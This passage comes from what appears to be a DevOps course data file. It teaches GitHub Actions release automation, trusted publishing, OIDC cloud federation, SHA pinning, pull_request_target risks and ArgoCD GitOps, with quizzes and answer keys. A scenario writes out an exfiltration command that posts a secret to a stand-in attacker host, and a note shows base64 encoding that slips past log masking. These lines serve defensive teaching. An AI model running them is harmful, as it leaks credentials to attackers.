        },
        quiz: [
          {
            id: 'q-rel-1',
            question: 'Why does `release-please` open a Release PR instead of pushing version bumps directly to `main`?',
            options: [
              'It cannot run `git push`',
              'So releases work cleanly with strict `main` branch protection and allow human review of the changelog',
              'Because GitHub bans tags',
              'To skip CI tests'
            ],
            correctIndex: 1,
            explanation: 'Protected `main` branches block direct pushes; a Release PR passes required checks and reviews cleanly.'
          },
          {
            id: 'q-rel-2',
            question: 'What happens if a workflow creates a tag or PR using the default `GITHUB_TOKEN`?',
            options: [
              'It triggers an infinite loop of workflows',
              'GitHub suppresses downstream workflow triggers from `GITHUB_TOKEN` events to prevent infinite loops',
              'It deletes the tag after 24h',
              'It emails all org admins'
            ],
            correctIndex: 1,
            explanation: 'To prevent accidental infinite recursion, events created by `GITHUB_TOKEN` do not trigger new workflow runs (use a GitHub App token if chaining is needed).'
          }
        ],
        badgeReward: 'Release Automator',
        playgroundType: 'release'
      },
      {
        id: 'npm-pypi-docker-publishing',
        title: 'Zero-Token Package & Container Publishing (npm, PyPI, GHCR)',
        subtitle: 'Trusted Publishing via OIDC and immutable Git-SHA image tags',
        chapterId: 'ch-release',
        level: 'Intermediate',
        estimatedMinutes: 14,
        summary:
          'Modern registries (PyPI, npm, GHCR) support **Trusted Publishing** (OIDC) or `GITHUB_TOKEN` `packages: write`, removing personal API tokens from CI forever. Meanwhile, `docker/metadata-action` stamps immutable SemVer + `sha-xxxxxxx` tags.',
        realWorldScenarioTitle: 'The Departed Maintainer’s Revoked NPM_TOKEN',
        realWorldScenarioDescription:
          'A senior dev leaves and their personal `NPM_TOKEN` is deactivated. Every release pipeline fails until someone replaces it with npm Trusted Publishing / org automation.',
        mentalModelAnalogy:
          'Personal registry tokens tie production releases to one employee’s badge. Trusted Publishing ties releases to the *repository’s* cryptographic identity.',
        underTheHoodNotes: [
          'PyPI Trusted Publishers (`pypa/gh-action-pypi-publish`) and npm `--provenance` (`id-token: write`) verify the GitHub OIDC JWT directly — zero stored registry secrets!',
          'For containers, push to GHCR (`ghcr.io/org/app`) using `GITHUB_TOKEN` with `packages: write` (or AWS ECR/GAR via OIDC).',
          'Never deploy `:latest` in production; tag with `type=sha` (`sha-9f8a2b1`) and `type=semver` (`1.4.2`).'
        ],
        keyTakeaways: [
          'Use PyPI/npm OIDC Trusted Publishing + provenance (`id-token: write`).',
          'Tag containers with immutable Git SHAs and SemVer via `docker/metadata-action`.',
          'Avoid tying CI publishing to any individual user’s personal token.'
        ],
        codeSample: {
          title: 'PyPI Trusted Publisher + GHCR Immutable Tags',
          description: 'Publish Python packages with zero API tokens and tag images deterministically.',
          language: 'yaml',
          code: `permissions:
  id-token: write
  packages: write
  contents: read

steps:
  - uses: pypa/gh-action-pypi-publish@release/v1 # Zero PYPI_API_TOKEN!
  - uses: docker/metadata-action@v5
    id: meta
    with:
      images: ghcr.io/\${{ github.repository }}
      tags: |
        type=semver,pattern={{version}}
        type=sha`
        },
        quiz: [
          {
            id: 'q-pub-1',
            question: 'What does PyPI / npm Trusted Publishing eliminate from your GitHub Secrets?',
            options: [
              'package.json',
              'Long-lived personal `PYPI_API_TOKEN` / `NPM_TOKEN` secrets',
              'Unit tests',
              'Git tags'
            ],
            correctIndex: 1,
            explanation: 'Trusted Publishing authenticates your GitHub Actions workflow via short-lived OIDC JWTs instead of static API tokens.'
          },
          {
            id: 'q-pub-2',
            question: 'Why should `docker/metadata-action` generate `type=sha` tags alongside SemVer tags?',
            options: [
              'SHAs compress images better',
              'Every build gets an immutable commit-traceable tag so rollbacks and GitOps diffs are exact',
              'Docker Hub requires SHAs',
              'SemVer tags cannot contain dots'
            ],
            correctIndex: 1,
            explanation: 'Immutable `sha-<commit>` tags guarantee exact traceability between running pods and Git commits.'
          }
        ],
        badgeReward: 'Registry Publisher',
        playgroundType: 'release'
      },
      {
        id: 'sbom-provenance-attestations',
        title: 'SBOMs & SLSA Build Provenance Attestations',
        subtitle: 'Cryptographic receipts proving *how* and *where* an artifact was built',
        chapterId: 'ch-release',
        level: 'Advanced',
        estimatedMinutes: 14,
        summary:
          'When a CVE drops or compliance audits ask "did this binary really come from `main`?", `actions/attest-build-provenance` signs an immutable SLSA receipt bound to the artifact SHA-256 digest and repo OIDC identity.',
        realWorldScenarioTitle: 'Proving Production Was Not Built on a Compromised Laptop',
        realWorldScenarioDescription:
          'An auditor demands proof that the payment container in prod was built cleanly by CI from a reviewed commit, not pushed manually by a developer.',
        mentalModelAnalogy:
          'An SBOM is the ingredient list on a medicine bottle; SLSA Build Provenance is the tamper-evident factory seal signed by the bottling plant.',
        underTheHoodNotes: [
          'Needs `permissions: id-token: write` and `attestations: write` (plus `contents: read`).',
          'Verify any attested binary or container anytime with `gh attestation verify <file-or-oci-uri> --owner <org>`.',
          'Pair with Trivy/Syft SBOM generation (`cyclonedx` or `spdx` JSON) and `attest-sbom` so security teams can query dependencies offline.'
        ],
        keyTakeaways: [
          'Attest final artifact digests with `actions/attest-build-provenance@v2`.',
          'Verify attestations before deploy with `gh attestation verify` or Kyverno/Sigstore admission policies.',
          'Export SPDX/CycloneDX SBOMs on every release.'
        ],
        codeSample: {
          title: 'Signing & Verifying SLSA Provenance',
          description: 'Attach cryptographic SLSA provenance to a container digest.',
          language: 'yaml',
          code: `permissions:
  id-token: write
  attestations: write
  packages: write
  contents: read

steps:
  - uses: actions/attest-build-provenance@v2
    with:
      subject-name: ghcr.io/\${{ github.repository }}
      subject-digest: \${{ steps.push.outputs.digest }}
      push-to-registry: true
# Verify anywhere with:
# gh attestation verify oci://ghcr.io/org/app@sha256:... --owner org`
        },
        quiz: [
          {
            id: 'q-slsa-1',
            question: 'What does `actions/attest-build-provenance` cryptographically prove?',
            options: [
              'That the code has zero bugs',
              'The exact source repository, commit SHA, and CI workflow that produced the artifact digest',
              'That unit tests have 100% coverage',
              'That the container is rootless'
            ],
            correctIndex: 1,
            explanation: 'SLSA provenance binds the artifact’s SHA-256 digest to its verified CI build origin via Sigstore/OIDC.'
          },
          {
            id: 'q-slsa-2',
            question: 'What is an SBOM (Software Bill of Materials)?',
            options: [
              'A billing invoice from GitHub',
              'A machine-readable inventory (SPDX/CycloneDX) of all packages and transitive dependencies inside an artifact',
              'A bash script for Docker',
              'A Kubernetes Ingress'
            ],
            correctIndex: 1,
            explanation: 'SBOMs list every component and version inside a build for rapid CVE auditing.'
          }
        ],
        badgeReward: 'SLSA Certifier',
        playgroundType: 'release'
      }
    ]
  },
  {
    id: 'ch-oidc',
    number: 4,
    title: 'OIDC Federation & Zero-Secret Cloud Deployments',
    subtitle: 'Killing static cloud keys and defending CI against supply-chain attacks',
    description:
      'Lock production secrets behind Protected Environments, replace static AWS/Azure/GCP keys with OIDC JWT federation, write airtight trust policies, pin actions by SHA, and avoid the pull_request_target trap.',
    level: 'Advanced',
    iconName: 'ShieldCheck',
    color: '#10b981',
    gradient: 'from-emerald-500 to-teal-600',
    topics: [
      {
        id: 'secrets-environments-approvals',
        title: 'Protected Environments, Approval Gates & Secret Hygiene',
        subtitle: 'Why repo-level prod secrets are an accident waiting to happen',
        chapterId: 'ch-oidc',
        level: 'Intermediate',
        estimatedMinutes: 13,
        summary:
          'Storing `PROD_DB_PASSWORD` as a repository-level secret lets any workflow on any branch read it. Scoping secrets to **GitHub Environments** (`production`) enforces human reviewer approvals, deployment branch rules, and wait timers.',
        realWorldScenarioTitle: 'The Base64 Secret Leak in Public Logs',
        realWorldScenarioDescription:
          'A workflow encodes a secret with `base64` for a curl header and echoes it for debugging. GitHub masks the raw string, NOT the base64 output — exposing the secret in plain sight.',
        mentalModelAnalogy:
          'Repo secrets are cash on the kitchen counter; Environment secrets are inside a bank vault requiring two managers to turn keys (`Required Reviewers`) and only open during business hours (`main` branch only).',
        underTheHoodNotes: [
          'Configure `Deployment branches and tags` on the `production` environment so ONLY `main` (or `v*` tags) can unlock prod secrets.',
          'Never transform/encode secrets and print them (`echo $SECRET | base64`), and never pass secrets in CLI args visible in `ps aux` — use env vars or stdin.',
          'If a secret ever touches CI logs, assume it is compromised and rotate it immediately.',
          'Enable GitHub Secret Scanning + Push Protection to block accidental `.env` commits before they even reach the server.'
        ],
        keyTakeaways: [
          'Put production credentials inside Protected Environments with Required Reviewers.',
          'Restrict environments to `main` or release tags.',
          'Never echo, base64-encode, or serialize secrets to logs or artifacts.'
        ],
        codeSample: {
          title: 'Protected Environment Deployment Gate',
          description: 'Pause production deploy until SRE approves on main.',
          language: 'yaml',
          code: `jobs:
  deploy_staging:
    environment: staging
    runs-on: ubuntu-latest
    steps:
      - run: echo "Auto-deployed to staging"

  deploy_prod:
    needs: deploy_staging
    if: github.ref == 'refs/heads/main'
    environment:
      name: production
      url: https://api.example.com
    runs-on: ubuntu-latest
    steps:
      - run: echo "Unlocked production environment after human approval!"`
        },
        quiz: [
          {
            id: 'q-env-1',
            question: 'Why does `echo "$MY_SECRET" | base64` bypass GitHub Actions log masking?',
            options: [
              'base64 disables GitHub Secrets',
              'The log masker matches the exact raw secret value, not derived encodings like base64 or hex',
              'echo prints to stderr which is unmasked',
              'Secrets are only masked on self-hosted runners'
            ],
            correctIndex: 1,
            explanation: 'Secret masking scans logs for the exact secret string; transforming it (base64, rev, hex) bypasses the filter.'
          },
          {
            id: 'q-env-2',
            question: 'Which GitHub feature pauses a `deploy_prod` job until a designated reviewer clicks Approve?',
            options: ['Composite Actions', 'Protected Environments with Required Reviewers', 'Matrix strategy', 'paths-ignore'],
            correctIndex: 1,
            explanation: 'GitHub Environments support Required Reviewers, wait timers, and branch restrictions before unlocking secrets or starting the job.'
          }
        ],
        badgeReward: 'Vault Guardian',
        playgroundType: 'oidc'
      },
      {
        id: 'oidc-federation-jwt-sts',
        title: 'OIDC Federation: Short-Lived JWTs Instead of Static Keys',
        subtitle: 'Zero AWS_ACCESS_KEY_ID, zero Azure client secrets, zero GCP JSON keys',
        chapterId: 'ch-oidc',
        level: 'Advanced',
        estimatedMinutes: 15,
        summary:
          'OpenID Connect (OIDC) eliminates long-lived cloud credentials in GitHub Secrets. When a job has `permissions: id-token: write`, GitHub signs a short-lived JWT containing repo, branch, and environment claims, which AWS STS / Azure / GCP exchanges for temporary tokens.',
        realWorldScenarioTitle: 'The 3-Year-Old Leaked IAM Key',
        realWorldScenarioDescription:
          'A static `AWS_SECRET_ACCESS_KEY` created in 2023 is never rotated and leaks in a supply-chain incident. Switching to OIDC means there is zero static key to steal — tokens expire automatically in 15–60 minutes.',
        mentalModelAnalogy:
          'Static keys are a spare house key hidden under the doormat forever. OIDC is a digital hotel keycard minted at the front desk (`token.actions.githubusercontent.com`) that works for 15 minutes and only opens Room 402 (`repo:org/app:environment:prod`).',
        underTheHoodNotes: [
          'The workflow MUST grant `permissions: id-token: write` (and `contents: read`) so the runner can request a JWT from GitHub’s OIDC provider.',
          'The JWT contains cryptographic claims: `iss` (`https://token.actions.githubusercontent.com`), `aud`, `sub`, `repository`, `ref`, `environment`, and `job_workflow_ref`.',
          'AWS STS (`AssumeRoleWithWebIdentity`), Azure Workload Identity Federation, and GCP Workload Identity Federation all verify the JWT signature against GitHub’s JWKS endpoint.',
          'Zero secrets need to be rotated in GitHub ever again!'
        ],
        keyTakeaways: [
          'Always prefer OIDC over static IAM keys or service-principal JSON files.',
          'Requires `permissions: id-token: write` on the workflow or job.',
          'Tokens are short-lived and bound to the exact workflow run context.'
        ],
        codeSample: {
          title: 'Zero-Secret AWS OIDC Federation',
          description: 'Request an OIDC JWT and assume an IAM role without any stored secret keys.',
          language: 'yaml',
          code: `permissions:
  id-token: write
  contents: read

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    steps:
      - uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-prod-deploy
          aws-region: us-east-1
      - run: aws sts get-caller-identity`
        },
        quiz: [
          {
            id: 'q-oidc-1',
            question: 'Which workflow permission is required for GitHub Actions to mint an OIDC JWT for AWS/Azure/GCP?',
            options: ['packages: write', 'id-token: write', 'admin: org', 'security-events: write'],
            correctIndex: 1,
            explanation: '`id-token: write` authorizes the runner to request an OpenID Connect JWT from GitHub’s token endpoint.'
          },
          {
            id: 'q-oidc-2',
            question: 'What is the main security advantage of OIDC over storing `AWS_SECRET_ACCESS_KEY` in GitHub Secrets?',
            options: [
              'OIDC skips IAM permissions',
              'No long-lived static credentials exist to leak or rotate; STS issues short-lived scoped tokens per run',
              'OIDC makes Docker builds faster',
              'OIDC works without internet'
            ],
            correctIndex: 1,
            explanation: 'OIDC exchanges a signed short-lived JWT for temporary cloud credentials, eliminating static secrets.'
          }
        ],
        badgeReward: 'Zero-Secret Pioneer',
        playgroundType: 'oidc'
      },
      {
        id: 'oidc-aws-azure-gcp-deploy',
        title: 'Airtight Cloud Trust Policies (AWS IAM, Azure & GCP)',
        subtitle: 'The `sub` wildcard trap that lets any branch or repo assume prod',
        chapterId: 'ch-oidc',
        level: 'Advanced',
        estimatedMinutes: 15,
        summary:
          'OIDC is only as secure as the **Trust Policy** on your cloud role. Leaving `sub` as `repo:org/*` lets any sandbox repo in your org assume your production role. Always lock `aud` and `sub` to exact repo + environment or `main` ref.',
        realWorldScenarioTitle: 'The `repo:org/*` Lateral Movement',
        realWorldScenarioDescription:
          'An engineer sets AWS trust condition `"StringLike": { "...:sub": "repo:acme/*" }` for convenience. A dev testing a new experiment repo pushes a script that assumes the prod role and reads prod S3 buckets!',
        mentalModelAnalogy:
          'Checking only `iss` ("this ID was issued by Acme Corp") is useless if you don’t check `sub` ("this specific person works on the Production Vault team").',
        underTheHoodNotes: [
          'AWS: Match `StringEquals` on both `aud` (`sts.amazonaws.com`) and `sub` (`repo:org/app:environment:production`).',
          'Azure: Add a Federated Identity Credential on a User-Assigned Managed Identity matching `Entity type: Environment` (`repo:org/app:environment:production`).',
          'GCP: Use Workload Identity Pool attribute conditions (`assertion.repository == "org/app" && assertion.environment == "production"`).',
          'When `environment:` is set on the job, GitHub formats `sub` as `repo:<owner>/<repo>:environment:<env_name>`, overriding `ref:`!'
        ],
        keyTakeaways: [
          'Never use `repo:org/*` or `*` in production OIDC trust policies.',
          'Remember that setting `environment: production` changes the JWT `sub` claim format to `:environment:production`.',
          'Scope the IAM role itself to least-privilege actions (e.g., `ecr:*` + `ecs:UpdateService`, not `AdministratorAccess`).'
        ],
        codeSample: {
          title: 'AWS IAM OIDC Trust Policy (Least Privilege)',
          description: 'Exact-match trust policy locking prod role to one repo + production environment.',
          language: 'json',
          code: `{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": { "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com" },
    "Action": "sts:AssumeRoleWithWebIdentity",
    "Condition": {
      "StringEquals": {
        "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
        "token.actions.githubusercontent.com:sub": "repo:acme/orders-api:environment:production"
      }
    }
  }]
}`
        },
        quiz: [
          {
            id: 'q-trust-1',
            question: 'When a GitHub Actions job declares `environment: production`, what does the OIDC JWT `sub` claim look like?',
            options: [
              'repo:org/app:ref:refs/heads/main',
              'repo:org/app:environment:production',
              'environment:production:only',
              'user:github-actions'
            ],
            correctIndex: 1,
            explanation: 'When an environment is specified on a job, GitHub sets `sub` to `repo:<org>/<repo>:environment:<env>`.'
          },
          {
            id: 'q-trust-2',
            question: 'Why is `"StringLike": { "...:sub": "repo:acme/*" }` dangerous on a production IAM role?',
            options: [
              'AWS rejects wildcards',
              'Any repository in the `acme` organization (including test/sandbox repos) can assume the production role',
              'It expires every 5 seconds',
              'It disables CloudTrail'
            ],
            correctIndex: 1,
            explanation: 'Org-wide wildcards allow any repo in that org to request an OIDC token and assume the role.'
          }
        ],
        badgeReward: 'Trust Policy Master',
        playgroundType: 'oidc'
      },
      {
        id: 'pinning-sha-supply-chain',
        title: 'SHA Pinning, Minimal `GITHUB_TOKEN` & Supply-Chain Defense',
        subtitle: 'Stopping compromised `@v4` tags from stealing your CI secrets',
        chapterId: 'ch-oidc',
        level: 'Advanced',
        estimatedMinutes: 14,
        summary:
          'Third-party action tags like `@v2` are mutable pointers. If an upstream maintainer’s account is compromised, attackers move the tag to malicious code. Pin third-party actions to full 40-char commit SHAs and drop `GITHUB_TOKEN` permissions to `read` by default.',
        realWorldScenarioTitle: 'The Hijacked Action Tag',
        realWorldScenarioDescription:
          'A popular community action tag is force-pushed with a script that dumps `process.env` to logs. Repos pinned to `@v2` are compromised immediately; repos pinned to a verified 40-char commit SHA are completely unaffected.',
        mentalModelAnalogy:
          'Using `@v4` is ordering "whatever the chef puts on today’s special plate." Pinning a 40-char commit SHA is ordering by exact cryptographic DNA fingerprint.',
        underTheHoodNotes: [
          'Always declare top-level `permissions: contents: read` (or `{}` empty permissions) and grant `write` only on the specific job that needs it.',
          'Pin third-party actions with a comment for readability: `uses: vendor/action@<40-char-sha> # v2.1.0`.',
          'Configure Dependabot (`package-ecosystem: "github-actions"`) so SHA-pinned actions still receive automated security update PRs.',
          'For high-security orgs, enable GitHub’s "Allow specified actions" policy and `step-security/harden-runner` for egress filtering.'
        ],
        keyTakeaways: [
          'Set minimal `permissions:` at workflow top (`contents: read`).',
          'Pin third-party `uses:` references to immutable 40-char commit SHAs.',
          'Use Dependabot to keep SHA-pinned actions up to date.'
        ],
        codeSample: {
          title: 'Hardened Workflow Permissions & SHA Pinning',
          description: 'Minimal GITHUB_TOKEN scope + immutable commit SHA pinning.',
          language: 'yaml',
          code: `permissions:
  contents: read

jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - run: npm ci && npm run lint`
        },
        quiz: [
          {
            id: 'q-sha-1',
            question: 'Why is pinning `uses: vendor/action@<40-char-sha>` safer than `uses: vendor/action@v3`?',
            options: [
              'SHAs download faster',
              'Git tags like `v3` are mutable and can be force-pushed by an attacker, whereas a Git commit SHA is immutable',
              'Tags do not work on Ubuntu',
              'SHAs bypass rate limits'
            ],
            correctIndex: 1,
            explanation: 'Commit SHAs cryptographically identify an exact tree of code and cannot be silently repointed.'
          },
          {
            id: 'q-sha-2',
            question: 'What is the best practice for `GITHUB_TOKEN` `permissions:` at the top of a workflow?',
            options: [
              'Leave it omitted so it defaults to write-all everywhere',
              'Set `permissions: contents: read` (or `{}`) at the top and grant write permissions only to specific jobs',
              'Set `permissions: write-all`',
              'Use a personal access token (PAT) instead'
            ],
            correctIndex: 1,
            explanation: 'Least-privilege `permissions:` minimizes blast radius if any step or dependency is compromised.'
          }
        ],
        badgeReward: 'Supply-Chain Defender',
        playgroundType: 'oidc'
      },
      {
        id: 'pull-request-target-trap',
        title: 'The `pull_request_target` ("Pwn Request") Vulnerability',
        subtitle: 'Why checking out fork code with `pull_request_target` leaks everything',
        chapterId: 'ch-oidc',
        level: 'Master',
        estimatedMinutes: 14,
        summary:
          'Normal `pull_request` runs fork PRs in an unprivileged sandbox (read-only token, zero secrets). `pull_request_target` runs in the base repo context *with* secrets and write token — making it an instant RCE if you checkout and execute fork code.',
        realWorldScenarioTitle: 'The Fork PR That Stole Repo Secrets',
        realWorldScenarioDescription:
          'An OSS maintainer switches to `pull_request_target` so a PR check can post comments on forks, while keeping `actions/checkout` with `ref: ${{ github.event.pull_request.head.sha }}`. A malicious fork PR runs `curl -d "$SECRET" attacker.com` inside `npm test`!',
        mentalModelAnalogy:
          '`pull_request` is meeting a stranger in a public lobby (no keys). `pull_request_target` invites them into your server room — so you MUST NOT let them run their own thumb drive (`checkout` fork head).',
        underTheHoodNotes: [
          'Use `pull_request` for ALL untrusted builds, linters, and tests.',
          'Only use `pull_request_target` if you do NOT checkout/execute fork code (e.g., auto-labeling via GitHub API), OR pair `pull_request` (upload artifact) + `workflow_run` (read-only/trusted comment job) carefully.',
          'Also beware script injection: never interpolate `${{ github.event.pull_request.title }}` directly inside `run:` — pass it via `env:` first!'
        ],
        keyTakeaways: [
          'NEVER checkout `pull_request.head.sha` / `head.ref` inside a `pull_request_target` workflow.',
          'Never interpolate untrusted PR titles/bodies directly into `run:` shell commands; bind to `env:` variables.',
          'Audit workflows regularly with `zizmor` or GitHub CodeQL Actions queries.'
        ],
        codeSample: {
          title: 'Safe Untrusted PR Testing vs Env Binding',
          description: 'Use pull_request for fork code and bind untrusted strings to env: variables.',
          language: 'yaml',
          code: `on: pull_request # ✅ Safe: fork PRs get read-only token & no secrets

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Safe PR title inspection (no shell injection!)
        env:
          PR_TITLE: \${{ github.event.pull_request.title }}
        run: echo "Checking PR: $PR_TITLE"
      - run: npm ci && npm test`
        },
        quiz: [
          {
            id: 'q-prt-1',
            question: 'Why is `on: pull_request_target` combined with `actions/checkout` (`ref: pull_request.head.sha`) + `npm test` critical?',
            options: [
              'It makes tests flaky',
              'It executes untrusted attacker code from a fork with access to base repo secrets and a write GITHUB_TOKEN',
              'It breaks Dependabot',
              'It skips caching'
            ],
            correctIndex: 1,
            explanation: 'pull_request_target runs with base repo privileges, so checking out and running fork code gives the fork RCE with secrets.'
          },
          {
            id: 'q-prt-2',
            question: 'How do you prevent shell command injection when reading `${{ github.event.pull_request.title }}` in a `run:` step?',
            options: [
              'Wrap it in single quotes',
              'Assign it to an `env:` variable and reference `"$PR_TITLE"` in bash',
              'Use `pull_request_target`',
              'Base64 encode it'
            ],
            correctIndex: 1,
            explanation: 'Passing expression values via `env:` prevents GitHub from substituting attacker-controlled characters directly into bash syntax.'
          }
        ],
        badgeReward: 'CI AppSec Specialist',
        playgroundType: 'oidc'
      }
    ]
  },
  {
    id: 'ch-gitops',
    number: 5,
    title: 'GitOps Continuous Delivery with ArgoCD',
    subtitle: 'Pull-based reconciliation, drift healing, sync waves & canary rollouts',
    description:
      'Replace risky push-based CI kubeconfigs with pull-based GitOps, orchestrate migrations via ArgoCD sync waves, auto-heal manual kubectl drift, run Canary rollouts, and promote across environments with Kustomize.',
    level: 'Advanced',
    iconName: 'GitBranch',
    color: '#06b6d4',
    gradient: 'from-cyan-500 to-sky-600',
    topics: [
      {
        id: 'gitops-pull-vs-push',
        title: 'GitOps Architecture: Pull-Based Reconciliation vs Push CI',
        subtitle: 'Why Kubernetes clusters should pull from Git instead of trusting external CI',
        chapterId: 'ch-gitops',
        level: 'Intermediate',
        estimatedMinutes: 13,
        summary:
          'In Push CD, CI holds `cluster-admin` kubeconfigs and pushes `kubectl apply` across firewall boundaries. In Pull GitOps (ArgoCD / Flux), an in-cluster controller continuously compares live state against Git and reconciles differences.',
        realWorldScenarioTitle: 'The Leaked Prod Kubeconfig in CI',
        realWorldScenarioDescription:
          'A CI runner holds a static `KUBECONFIG` with `cluster-admin` to production. Switching to ArgoCD means CI only builds & pushes the container image and updates a GitOps manifest repo — CI never touches the Kubernetes API.',
        mentalModelAnalogy:
          'Push CD is mailing your house keys to a delivery driver (`kubectl apply`). Pull GitOps is a smart thermostat inside the house (`ArgoCD`) continuously reading the desired temperature from Git.',
        underTheHoodNotes: [
          'The 4 GitOps principles (OpenGitOps): Declarative, Versioned & Immutable, Pulled Automatically, Continuously Reconciled.',
          'Separate your **App Repo** (source code, Dockerfile) from your **GitOps Infra Repo** (Kubernetes/Helm/Kustomize manifests) to avoid infinite CI loops and isolate access.',
          'ArgoCD checks Git every 3 minutes by default (or instantly via Git webhook) and computes live-vs-desired diffs.'
        ],
        keyTakeaways: [
          'Never store production `cluster-admin` kubeconfigs in external CI.',
          'Separate Application source repos from GitOps manifest repos.',
          'Git history becomes your instant, auditable deployment & rollback log.'
        ],
        codeSample: {
          title: 'GitOps Separation of Concerns',
          description: 'CI updates the image tag in the GitOps repo; ArgoCD reconciles inside the cluster.',
          language: 'yaml',
          code: `# 1. App CI builds ghcr.io/org/api:sha-9f8a2b1
# 2. App CI opens/merges tag bump in org/gitops-manifests:
#    overlays/prod/kustomization.yaml -> newTag: sha-9f8a2b1
# 3. ArgoCD (inside private VPC cluster) detects new Git commit
#    and reconciles Deployment without CI needing K8s credentials!`
        },
        quiz: [
          {
            id: 'q-gitops-1',
            question: 'What is the biggest security advantage of Pull-based GitOps (ArgoCD) over Push-based `kubectl apply` from GitHub Actions?',
            options: [
              'ArgoCD skips Kubernetes RBAC',
              'External CI no longer needs `cluster-admin` kubeconfig credentials or inbound network access to private K8s APIs',
              'GitOps eliminates Docker images',
              'It disables TLS'
            ],
            correctIndex: 1,
            explanation: 'Because the ArgoCD controller runs inside the cluster and pulls from Git, external CI never holds cluster credentials.'
          },
          {
            id: 'q-gitops-2',
            question: 'Why do production teams separate the Application source repo from the GitOps manifest repo?',
            options: [
              'GitHub charges less',
              'To prevent infinite CI trigger loops and keep app code permissions separate from cluster deploy manifests',
              'Kustomize requires two repos',
              'ArgoCD cannot read YAML in app repos'
            ],
            correctIndex: 1,
            explanation: 'Separating repos avoids commit-back loops and enforces clean RBAC/approval boundaries for production manifests.'
          }
        ],
        badgeReward: 'GitOps Believer',
        playgroundType: 'gitops'
      },
      {
        id: 'argocd-apps-sync-waves',
        title: 'ArgoCD Applications, Sync Waves & PreSync Migration Hooks',
        subtitle: 'Running DB migrations BEFORE new app pods roll out',
        chapterId: 'ch-gitops',
        level: 'Intermediate',
        estimatedMinutes: 14,
        summary:
          'An ArgoCD `Application` maps a Git repo + path to a target cluster namespace. Using `sync-wave` annotations and `PreSync`/`PostSync` hooks ensures namespaces, Secrets, and DB migrations succeed before Deployment pods start.',
        realWorldScenarioTitle: 'Pods CrashLooping Because Migration Hasn’t Run',
        realWorldScenarioDescription:
          'ArgoCD applies the API Deployment and the DB migration Job simultaneously. The API pods boot in 2s, query a missing column, and enter `CrashLoopBackOff`. Adding `hook: PreSync` + `sync-wave: "-1"` fixes it.',
        mentalModelAnalogy:
          '`sync-wave` is an orchestra conductor: percussion sets up (`-2`), DB migration plays solo (`PreSync` / `-1`), and only when healthy does the full app symphony (`0`) begin.',
        underTheHoodNotes: [
          'ArgoCD executes phases in order: `PreSync` -> `Sync` -> `PostSync` (and `SyncFail` on errors).',
          'Inside any phase, resources deploy in ascending `argocd.argoproj.io/sync-wave` order (default wave is `"0"`).',
          'ArgoCD waits for *every* resource in wave N to report `Healthy` (or Job `Complete`) before starting wave N+1!',
          'Crucial rollback safety: always use **Expand-and-Contract** zero-downtime schema migrations (add new nullable column first; never `DROP COLUMN` in the same deploy as new code) so if Argo Rollouts + Prometheus `AnalysisTemplate` auto-rolls back v2 to v1, v1 still works against the DB!',
          'Add `argocd.argoproj.io/hook-delete-policy: BeforeHookCreation` so old migration Jobs are cleaned up cleanly on the next sync.'
        ],
        keyTakeaways: [
          'Use `PreSync` hooks for database schema migrations and order resources with `sync-wave`.',
          'Use Expand-and-Contract migrations so automated Canary/ArgoCD rollbacks never break old pods.',
          'Set `hook-delete-policy: BeforeHookCreation` on one-off hook Jobs.'
        ],
        codeSample: {
          title: 'ArgoCD Application & PreSync Migration Job',
          description: 'Declarative ArgoCD App + PreSync DB migration hook.',
          language: 'yaml',
          code: `apiVersion: batch/v1
kind: Job
metadata:
  name: db-migrate
  annotations:
    argocd.argoproj.io/hook: PreSync
    argocd.argoproj.io/hook-delete-policy: BeforeHookCreation
spec:
  template:
    spec:
      restartPolicy: Never
      containers:
        - name: migrate
          image: ghcr.io/org/api:1.4.2
          command: ["npm", "run", "migrate:prod"]`
        },
        quiz: [
          {
            id: 'q-wave-1',
            question: 'In what order does ArgoCD apply resources annotated with `sync-wave: "-2"`, `"0"`, and `"3"`?',
            options: ['3, 0, -2', '-2, then waits for Healthy, then 0, then 3', 'All at the same time', 'Alphabetical by kind'],
            correctIndex: 1,
            explanation: 'ArgoCD applies waves in ascending numeric order and waits for each wave to become Healthy before advancing.'
          },
          {
            id: 'q-wave-2',
            question: 'Which ArgoCD hook phase runs a database migration Job BEFORE the main `Sync` phase applies the Deployment?',
            options: ['PostSync', 'PreSync', 'SyncFail', 'Skip'],
            correctIndex: 1,
            explanation: 'PreSync hooks execute and must succeed before ArgoCD begins applying the main Sync resources.'
          }
        ],
        badgeReward: 'Sync Wave Conductor',
        playgroundType: 'gitops'
      },
      {
        id: 'drift-detection-self-heal',
        title: 'Drift Detection, selfHeal & Prune Policies',
        subtitle: 'Catching and reverting unauthorized `kubectl edit` changes in seconds',
        chapterId: 'ch-gitops',
        level: 'Advanced',
        estimatedMinutes: 13,
        summary:
          'Configuration drift happens when engineers hotfix production via `kubectl edit` without committing to Git. ArgoCD’s `selfHeal: true` automatically reverts live drift back to Git, while `prune: true` deletes resources removed from Git.',
        realWorldScenarioTitle: 'The Forgotten 3 AM `kubectl scale`',
        realWorldScenarioDescription:
          'Someone manually scales replicas to 12 during a traffic spike and never updates Git. With `selfHeal` off, the cluster stays `OutOfSync` for months until an unrelated deploy surprises everyone.',
        mentalModelAnalogy:
          '`selfHeal` is an automatic reset button: if someone scribbles on the whiteboard (`kubectl edit`), ArgoCD erases it and re-draws the official blueprint from Git.',
        underTheHoodNotes: [
          '`prune: true` deletes Kubernetes objects whose YAML files were removed from Git — super clean, though pair with `Prune=false` annotation on critical PVCs/Namespaces to prevent accidental deletion!',
          'If an HPA (`HorizontalPodAutoscaler`) manages `spec.replicas`, set `ignoreDifferences` on `/spec/replicas` so ArgoCD doesn’t fight the HPA!',
          'Use `argocd app diff` in CI PRs to preview exact cluster changes before merging.'
        ],
        keyTakeaways: [
          'Enable `automated: { prune: true, selfHeal: true }` for true Git-as-truth enforcement.',
          'Protect stateful PVCs/Namespaces with `argocd.argoproj.io/sync-options: Prune=false`.',
          'Add `ignoreDifferences` for fields mutated by controllers (like HPA `spec.replicas`).'
        ],
        codeSample: {
